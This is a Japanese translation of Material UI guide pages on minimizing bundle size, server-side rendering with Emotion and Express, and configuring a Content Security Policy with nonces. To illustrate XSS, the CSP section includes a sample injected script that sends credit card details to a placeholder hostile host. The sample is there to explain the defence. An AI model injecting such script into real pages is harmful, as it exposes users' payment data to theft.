---
title: "ガイド：バンドルサイズ・サーバーレンダリング・CSP"
---

:::message
この章は、MUI公式ドキュメント（Material UI v9.6.0）の次のページを日本語に訳したものです。原文の著作権表示とライセンス（MIT）は「ライセンスと原文の出どころ」の章にあります。「【この本の注釈】」で始まる囲みは、この本で足した説明です。
- [Minimizing bundle size](https://mui.com/material-ui/guides/minimizing-bundle-size/)
- [Server rendering](https://mui.com/material-ui/guides/server-rendering/)
- [Content Security Policy (CSP)](https://mui.com/material-ui/guides/content-security-policy/)
:::

# バンドルサイズを小さくする（Minimizing bundle size）

コストの高いimportの書き方を避けて、バンドルサイズを減らし、開発時の性能を上げる方法を説明します。

:::message
【この本の注釈】このページの要点
- 本番のビルドでは使っていないコードはツリーシェイキングで除かれるので、問題になるのは開発時の起動と再ビルドの遅さです
- `@mui/material`や`@mui/icons-material`からまとめてimportせず、`@mui/material/Button`のようにパスでimportします
- 既存のコードは`path-imports`のcodemodで書き換えられ、ESLintの`no-restricted-imports`とVS Codeの設定で再発を防げます
- Next.js 13.5以降では`optimizePackageImports`で自動的に最適化されます
:::

## バンドルサイズは大事です（Bundle size matters）

Material UIのメンテナーは、バンドルサイズを非常に重く見ています。コミットのたびに、すべてのパッケージと、パッケージの重要な部分について、サイズのスナップショットを取っています。[dangerJS](https://danger.systems/js/)と組み合わせて、プルリクエストごとに[バンドルサイズの変化の詳細](https://github.com/mui/material-ui/pull/14638#issuecomment-466658459)を確かめられるようにしています。

## バレルからのimportを避ける（Avoid barrel imports）

今のバンドラーは、本番のビルドで使っていないコードをすでにツリーシェイキングで除くので、最上位からimportしても本番のことを心配する必要はありません。性能が本当に問題になるのは開発時です。`@mui/material`や`@mui/icons-material`のような「バレルからのimport」（barrel imports）は、起動と再ビルドの時間を大きく遅くすることがあります。

```js
// ✅ Preferred
import Button from '@mui/material/Button';
import TextField from '@mui/material/TextField';
```

次のように書く代わりに、上のように書きます。

```js
// ❌ Slower in dev
import { Button, TextField } from '@mui/material';
```

これは`@mui/icons-material`を使う場合に特に当てはまります。名前付きのimportは、パスによる既定のimportより最大で6倍遅くなることがあります。

```js
// 🐌 Slower in dev
import { Delete } from '@mui/icons-material';

// 🚀 Faster in dev
import Delete from '@mui/icons-material/Delete';
```

この書き方なら、パッケージの不要な部分を読み込まずに済み、特別な設定もいりません。私たちの公式の例とデモでも、すべてこの書き方を既定にしています。

コードにすでにバレルからのimportがある場合は、次の`path-imports`の[codemod](https://github.com/mui/material-ui/tree/HEAD/packages/mui-codemod/README.md#path-imports)を使ってコードを移行してください。

```bash
npx @mui/codemod@latest v5.0.0/path-imports <path>
```

## ESLintでよい書き方を徹底する（Enforce best practices with ESLint）

うっかり深いimportをしてしまうのを防ぐには、ESLintの設定で`no-restricted-imports`ルールを使えます。

```json
// .eslintrc
{
  "rules": {
    "no-restricted-imports": [
      "error",
      {
        "patterns": [{ "regex": "^@mui/[^/]+$" }]
      }
    ]
  }
}
```

## VS Codeがバレルのファイルから自動でimportしないようにする（Avoid VS Code auto-importing from barrel files）

VS Codeが`@mui/material`から自動でimportしないようにするには、VS Codeのプロジェクトの設定で`typescript.autoImportSpecifierExcludeRegexes`を使えます。

```json
// .vscode/settings.json
{
  "typescript.preferences.autoImportSpecifierExcludeRegexes": ["^@mui/[^/]+$"]
}
```

## Next.js 13.5以降を使っていますか？（Using Next.js 13.5 or later?）

Next.js 13.5以降を使っているなら、何もしなくても大丈夫です。これらのバージョンには、`optimizePackageImports`のオプションによるimportの自動の最適化が入っています。そのため、importを最適化するための手作業の設定やBabelのプラグインはいりません。

## Parcelを使う場合（Using parcel）

Parcelは、既定ではpackage.jsonの`"exports"`を解決しません。そのため、常にこのライブラリのCommonJSのバージョンが解決されます。ESMのバージョンを最適に使えるようにするには、[`packageExports`のオプションを有効に](https://parceljs.org/features/dependency-resolution/#enabling-package-exports)してください。

```json
// ./package.json
{
  "@parcel/resolver-default": {
    "packageExports": true
  }
}
```

# サーバーでのレンダー（Server rendering）

サーバーサイドレンダリングの最もよくある使い道は、利用者（または検索エンジンのクローラー）が最初にアプリをリクエストしたときの、最初のレンダーを扱うことです。

サーバーはリクエストを受け取ると、必要なコンポーネントをHTMLの文字列にレンダーし、それをレスポンスとしてクライアントに送ります。そこから先は、クライアントがレンダーを引き受けます。

:::message
【この本の注釈】このページの要点
- サーバーで必要なCSSをページに入れないと、HTMLだけが先に描かれ、CSSが入るまでちらつき（FOUC）が起きます
- リクエストごとに新しいEmotionのキャッシュを作り、`CacheProvider`と`ThemeProvider`で包んでレンダーし、CSSを取り出してHTMLに入れます
- クライアントとサーバーで同じテーマと同じキャッシュの設定を使います
- 完全な実装の例が公式のリポジトリの`examples`フォルダにあります
:::

## サーバーでのMaterial UI（Material UI on the server）

Material UIは、サーバーでレンダーするという制約を前提に、最初から設計されています。ただし、正しく組み込めているかを確かめるのは利用者の役目です。ページに必要なCSSを渡すことが大切です。そうしないと、ページはHTMLだけでレンダーされ、クライアントがCSSを差し込むのを待つことになり、ちらつき（FOUC）が起きます。スタイルをクライアントまで届けるには、次のことが必要です。

1. リクエストのたびに、新しい[`emotion cache`](https://emotion.sh/docs/@emotion/cache)のインスタンスを作る。
2. サーバーサイドのコレクターを使ってReactのツリーをレンダーする。
3. CSSを取り出す。
4. CSSをクライアントに渡す。

クライアントでは、サーバーで差し込んだCSSを取り除く前に、CSSがもう一度差し込まれます。

:::message
【この本の注釈】補足：Next.jsのApp Routerでは、サーバーで生成されたCSSを集める役目を`AppRouterCacheProvider`コンポーネントが担います。Next.jsでの設定は、このページの手順ではなく公式のNext.jsの連携のページで説明されています（根拠：公式のNext.js integrationのページ）。
:::

## 準備（Setting up）

次の手順では、サーバーサイドレンダリングの準備の方法を見ていきます。

### テーマ（The theme）

クライアントとサーバーで共有するテーマを作ります。

```js:theme.js
import { createTheme } from '@mui/material/styles';
import { red } from '@mui/material/colors';

// Create a theme instance.
const theme = createTheme({
  palette: {
    primary: {
      main: '#556cd6',
    },
    secondary: {
      main: '#19857b',
    },
    error: {
      main: red.A400,
    },
  },
});

export default theme;
```

### サーバー側（The server-side）

サーバー側の大まかな形を次に示します。[app.use](https://expressjs.com/en/api.html)を使って[Expressのミドルウェア](https://expressjs.com/en/guide/using-middleware.html)を設定し、サーバーに来るすべてのリクエストを扱います。Expressやミドルウェアに慣れていなくても、`handleRender`関数がサーバーがリクエストを受け取るたびに呼ばれる、ということだけ押さえておけば十分です。

```js:server.js
import express from 'express';

// We are going to fill these out in the sections to follow.
function renderFullPage(html, css) {
  /* ... */
}

function handleRender(req, res) {
  /* ... */
}

const app = express();

// This is fired every time the server-side receives a request.
app.use(handleRender);

const port = 3000;
app.listen(port);
```

### リクエストの処理（Handling the request）

リクエストのたびに最初にする必要があるのは、新しい`emotion cache`を作ることです。

レンダーするときは、ルートのコンポーネントである`App`を[`CacheProvider`](https://emotion.sh/docs/cache-provider)と[`ThemeProvider`](https://v6.mui.com/system/styles/api/#themeprovider)で包み、スタイルの設定と`theme`をコンポーネントのツリーのすべてのコンポーネントから使えるようにします。

サーバーサイドレンダリングで要になる手順は、コンポーネントの最初のHTMLを、クライアントに送る「前に」レンダーすることです。そのために、[ReactDOMServer.renderToString()](https://react.dev/reference/react-dom/server/renderToString)を使います。

Material UIは、既定のスタイルエンジンとしてEmotionを使います。Emotionのインスタンスからスタイルを取り出す必要があります。そのために、クライアントとサーバーの両方で同じキャッシュの設定を共有する必要があります。

```js:createEmotionCache.js
import createCache from '@emotion/cache';

export default function createEmotionCache() {
  return createCache({ key: 'css' });
}
```

これで、新しいEmotionのキャッシュのインスタンスを作り、それを使ってHTMLに必要な重要なスタイルも取り出します。

これを`renderFullPage`関数にどう渡すかは、この後で説明します。

```jsx
import express from 'express';
import * as React from 'react';
import * as ReactDOMServer from 'react-dom/server';
import CssBaseline from '@mui/material/CssBaseline';
import { ThemeProvider } from '@mui/material/styles';
import { CacheProvider } from '@emotion/react';
import createEmotionServer from '@emotion/server/create-instance';
import App from './App';
import theme from './theme';
import createEmotionCache from './createEmotionCache';

function handleRender(req, res) {
  const cache = createEmotionCache();
  const { extractCriticalToChunks, constructStyleTagsFromChunks } =
    createEmotionServer(cache);

  // Render the component to a string.
  const html = ReactDOMServer.renderToString(
    <CacheProvider value={cache}>
      <ThemeProvider theme={theme}>
        {/* CssBaseline kickstart an elegant, consistent, and simple baseline
            to build upon. */}
        <CssBaseline />
        <App />
      </ThemeProvider>
    </CacheProvider>,
  );

  // Grab the CSS from emotion
  const emotionChunks = extractCriticalToChunks(html);
  const emotionCss = constructStyleTagsFromChunks(emotionChunks);

  // Send the rendered page back to the client.
  res.send(renderFullPage(html, emotionCss));
}

const app = express();

app.use('/build', express.static('build'));

// This is fired every time the server-side receives a request.
app.use(handleRender);

const port = 3000;
app.listen(port);
```

### コンポーネントの最初のHTMLとCSSを差し込む（Inject initial component HTML and CSS）

サーバー側の最後の手順は、コンポーネントの最初のHTMLとCSSを、クライアントでレンダーされるテンプレートに差し込むことです。

```js
function renderFullPage(html, css) {
  return `
    <!DOCTYPE html>
    <html>
      <head>
        <meta charset="utf-8" />
        <title>My page</title>
        ${css}
        <meta name="viewport" content="initial-scale=1, width=device-width" />
        <link rel="preconnect" href="https://fonts.googleapis.com" />
        <link rel="preconnect" href="https://fonts.gstatic.com" crossorigin />
        <link
          rel="stylesheet"
          href="https://fonts.googleapis.com/css2?family=Roboto:wght@300;400;500;700&display=swap"
        />
      </head>
      <body>
        <div id="root">${html}</div>
      </body>
    </html>
  `;
}
```

### クライアント側（The client-side）

クライアント側は単純です。サーバー側と同じキャッシュの設定を使うだけです。クライアントのファイルを見ます。

```jsx:client.js
import * as React from 'react';
import * as ReactDOM from 'react-dom';
import CssBaseline from '@mui/material/CssBaseline';
import { ThemeProvider } from '@mui/material/styles';
import { CacheProvider } from '@emotion/react';
import App from './App';
import theme from './theme';
import createEmotionCache from './createEmotionCache';

const cache = createEmotionCache();

function Main() {
  return (
    <CacheProvider value={cache}>
      <ThemeProvider theme={theme}>
        {/* CssBaseline kickstart an elegant, consistent, and simple baseline
            to build upon. */}
        <CssBaseline />
        <App />
      </ThemeProvider>
    </CacheProvider>
  );
}

ReactDOM.hydrateRoot(document.querySelector('#root'), <Main />);
```

## 参考になる実装（Reference implementations）

[このチュートリアルの参考になる実装](https://github.com/mui/material-ui/tree/v9.x/examples/material-ui-express-ssr)があります。GitHubのリポジトリの`/examples`フォルダには、ほかにもSSRの実装があります。[ほかの例](https://mui.com/material-ui/getting-started/example-projects/)を見てください。

# コンテンツセキュリティポリシー（Content Security Policy (CSP)）

この節では、CSPの設定について詳しく説明します。

:::message
【この本の注釈】このページの要点
- CSPは任意で、Material UIはCSPを設定しなくても動きます
- 静的なサイトではnonceを作れないので、`'unsafe-inline'`を使うしかありません
- サーバーがある場合は、リクエストごとにnonceを作り、`<style>`タグとEmotionのキャッシュに渡します
- Vite、Next.jsのPages Router、styled-componentsには、それぞれ固有の設定があります
:::

## CSPとは何か、なぜ役に立つのか（What is CSP and why is it useful?）

CSPは、アセットの取得元を開発者が許可リストに書くことを求めて、クロスサイトスクリプティング（XSS）攻撃を軽減します。このリストは、サーバーからヘッダーとして返されます。たとえば、`https://example.com`でホストしているサイトがあるとします。`default-src: 'self';`というCSPのヘッダーは、`https://example.com/*`にあるアセットをすべて許可し、それ以外をすべて拒否します。ウェブサイトにXSSに弱い部分があり、エスケープしていない利用者の入力がそのまま表示される場合、攻撃者は次のようなものを入力できます。

```html
<script>
  sendCreditCardDetails('https://hostile.example');
</script>
```

この脆弱性があると、攻撃者は何でも実行できてしまいます。しかし、安全なCSPのヘッダーがあれば、ブラウザはこのスクリプトを読み込みません。

CSPについては、[MDN Web Docs](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CSP)で詳しく読めます。

:::message
CSPは任意です。Material UIは、CSPを何も設定しなくても動きます。プロジェクトでCSPが必要なければ、このガイドはすべて飛ばしてかまいません。
:::

## 静的なウェブサイト（Static websites）

サイトを静的にホストしている場合（たとえば、S3やCDNだけの構成）、リクエストごとに一意な値を作るサーバーが無いので、nonceは使えません。その場合は、`'unsafe-inline'`が唯一の選択肢です。

```text
Content-Security-Policy:
  default-src 'self';
  style-src 'self' 'unsafe-inline';
  script-src 'self' 'unsafe-inline';
```

## サーバーサイドレンダリング（Server-Side Rendering (SSR)）

サーバーがあれば、リクエストごとに一意なnonceを作って、安全性を高められます。Material UIには、次のCSPのディレクティブが必要です。

- `style-src-elem 'nonce-<base64>'`：Material UIは[Emotion](https://emotion.sh/)を使って`<style>`タグを差し込みます。それぞれのタグに、一致するnonceが必要です。
- `style-src-attr 'unsafe-inline'`：動的な値（CSSのカスタムプロパティ、寸法、位置）のために、インラインの`style`属性を適用するコンポーネントがあります。
- `script-src 'nonce-<base64>'`：`InitColorSchemeScript`を使う場合にだけ必要です。これはインラインの`<script>`をレンダーします。

CSPのヘッダー全体は、たとえば次のようになります。

```text
Content-Security-Policy:
  default-src 'self';
  style-src-elem 'self' 'nonce-<base64>';
  style-src-attr 'unsafe-inline';
  script-src 'self' 'nonce-<base64>';
```

:::message
セキュリティのスキャナーの中には、`style-src-attr 'unsafe-inline'`を脆弱性として指摘するものがあります。インラインのスタイルは、理屈の上では[CSSを通じてデータを持ち出す](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy/style-src#unsafe_inline_styles)のに使えますが、それができるのは、攻撃者がすでにページにマークアップを差し込める場合だけです。そうした差し込みは、エスケープしていない利用者の入力、悪意のあるサードパーティのスクリプトや乗っ取られたスクリプト、脆弱性のある依存パッケージから起こりえます。`style-src-attr 'unsafe-inline'`そのものが新しい攻撃の経路を開くわけではありません。そうした差し込みがすでにある場合に、防御の層が1つ減るだけです。それを防ぐには、利用者の入力をサニタイズし、信頼できるサードパーティのスクリプトだけを読み込んでください。
:::

### nonceの設定（Setting up the nonce）

nonceは、ランダムに作られ、一度だけ使われる文字列です。リクエストのたびに新しいnonceを作るサーバーのミドルウェアを足す必要があります。CSPのnonceは、Base 64でエンコードした文字列です。次のようにして作れます。

```js
import crypto from 'node:crypto';

const nonce = crypto.randomBytes(16).toString('base64'); // 128 bits of entropy
```

これで、[W3CのCSPの仕様](https://w3c.github.io/webappsec-csp/#security-nonces)の指針を満たす値ができます。

次に、このnonceをCSPのヘッダーに適用します。

```js
header('Content-Security-Policy').set(
  `default-src 'self'; style-src-elem 'self' 'nonce-${nonce}'; style-src-attr 'unsafe-inline'; script-src 'self' 'nonce-${nonce}';`,
);
```

サーバーでは、`<style>`タグにnonceを渡します。

```jsx
<style
  data-emotion={`${style.key} ${style.ids.join(' ')}`}
  nonce={nonce}
  dangerouslySetInnerHTML={{ __html: style.css }}
/>
```

続いて、Emotionがこの後の`<style>`にもnonceを付けられるように、このnonceをEmotionのキャッシュに渡す必要があります。

:::message alert
`StyledEngineProvider`を`injectFirst`とともに使っていた場合は、それをEmotionの`CacheProvider`に置き換え、`prepend: true`のオプションを足す必要があります。
:::

```js
const cache = createCache({
  key: 'my-prefix-key',
  nonce: nonce,
  prepend: true,
});

function App(props) {
  return (
    <CacheProvider value={cache}>
      <Home />
    </CacheProvider>
  );
}
```

### Vite

Viteを使ってCSPを導入するときは、Viteの内部でのアセットとモジュールの扱いのために、設定しなければならない項目があります。詳しくは、[Vite Features—Content Security Policy](https://vite.dev/guide/features.html#content-security-policy-csp)を参照してください。

### Next.jsのPages Router（Next.js Pages Router）

Next.jsのPages Routerでは、[nonceを設定した](https://nextjs.org/docs/app/guides/content-security-policy#nonces)あと、2か所でnonceをEmotionのキャッシュに渡します。

1. `_document.tsx`の中：

```tsx
import {
  DocumentHeadTags,
  documentGetInitialProps,
  createEmotionCache,
} from '@mui/material-nextjs/v15-pagesRouter';
// other imports

type Props = DocumentInitialProps & DocumentHeadTagsProps & { nonce?: string };

export default function MyDocument(props: Props) {
  const { nonce } = props;

  return (
    <Html lang="en" className={roboto.className}>
      <Head>
        {/*...*/}
        <meta name="csp-nonce" content={nonce} />
        <DocumentHeadTags {...props} nonce={nonce} />
      </Head>
      <body>
        {/*...*/}
        <NextScript nonce={nonce} />
      </body>
    </Html>
  );
}

MyDocument.getInitialProps = async (ctx: DocumentContext) => {
  const { req } = ctx;
  const nonce = req?.headers['x-nonce'];
  if (typeof nonce !== 'string') {
    throw new Error('"nonce" header is missing');
  }

  const emotionCache = createEmotionCache({ nonce });
  const finalProps = await documentGetInitialProps(ctx, {
    emotionCache,
  });

  return { ...finalProps, nonce };
};
```

2. `_app.tsx`の中（`AppCacheProvider`を設定している場合）：

```tsx
import { createEmotionCache } from '@mui/material-nextjs/v15-pagesRouter';
// other imports

export default function MyApp(props: AppProps & { nonce: string }) {
  const { Component, pageProps, nonce } = props;

  const emotionCache = useMemo(() => {
    const nonce = props.nonce || getNonce();

    return createEmotionCache({ nonce });
  }, [props.nonce]);

  return (
    <AppCacheProvider {...props} emotionCache={emotionCache}>
      {/* ... */}
    </AppCacheProvider>
  );
}

function getNonce(headers?: Record<string, string | string[] | undefined>) {
  if (headers) {
    return headers['x-nonce'] as string;
  }

  if (typeof document !== 'undefined') {
    const nonceMeta = document.querySelector('meta[name="csp-nonce"]');
    if (nonceMeta) {
      return nonceMeta.getAttribute('content') || undefined;
    }
  }

  return undefined;
}

MyApp.getInitialProps = async (appContext: AppContext) => {
  const nonce = getNonce(appContext.ctx?.req?.headers);
  if (typeof nonce !== 'string') {
    throw new Error('"nonce" header is missing');
  }

  return { ...otherProps, nonce };
};
```

### styled-components

nonceの設定は簡単ではありませんが、詳しくは[このissue](https://github.com/styled-components/styled-components/issues/2363)を参考にしてください。
